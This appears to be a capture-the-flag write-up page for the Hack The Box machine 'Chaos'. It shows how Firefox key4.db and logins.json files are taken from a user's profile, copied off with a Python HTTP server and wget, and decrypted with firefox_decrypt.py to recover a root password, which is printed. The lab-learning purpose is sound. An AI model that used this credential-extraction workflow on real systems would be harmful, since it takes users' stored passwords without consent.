---
description: >-
  Offensive security notes for Extracting Firefox profile credentials, with
  practical commands, exploitation workflow, validation steps, and pentesting
  context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Extracting Firefox profile credentials

## **Extraction des Credentials Firefox**

In Ayush's `.mozilla` folder, we find `key4.db` and `logins.json`.

<figure><img src="../.gitbook/assets/{ABE56395-52E7-47A5-A158-2751DAA891DF}.png" alt=""><figcaption></figcaption></figure>

We transfer them to our machine:

<figure><img src="../.gitbook/assets/image (2879).png" alt=""><figcaption></figcaption></figure>

```bash
python3 -m http.server 8080
wget -r chaos.htb:8080
```

<figure><img src="../.gitbook/assets/{7F048C52-413C-411D-AA78-D13832493613}.png" alt=""><figcaption></figcaption></figure>

Decrypting credentials with `firefox_decrypt.py`:

{% embed url="https://github.com/unode/firefox_decrypt" %}

```bash
python3 firefox_decrypt.py chaos.htb:8080
```

We enter `jiujitsu` as the master password and recover:

<figure><img src="../.gitbook/assets/{CC0C45D8-BED8-4DDE-A59A-21B9B6FD2174}.png" alt=""><figcaption></figcaption></figure>

> Master password for chaos.htb:8080/bzo7sjt1.default profile
>
> Website: https://chaos.htb:10000
>
> Username: 'root' Password: 'Thiv8wrej/~
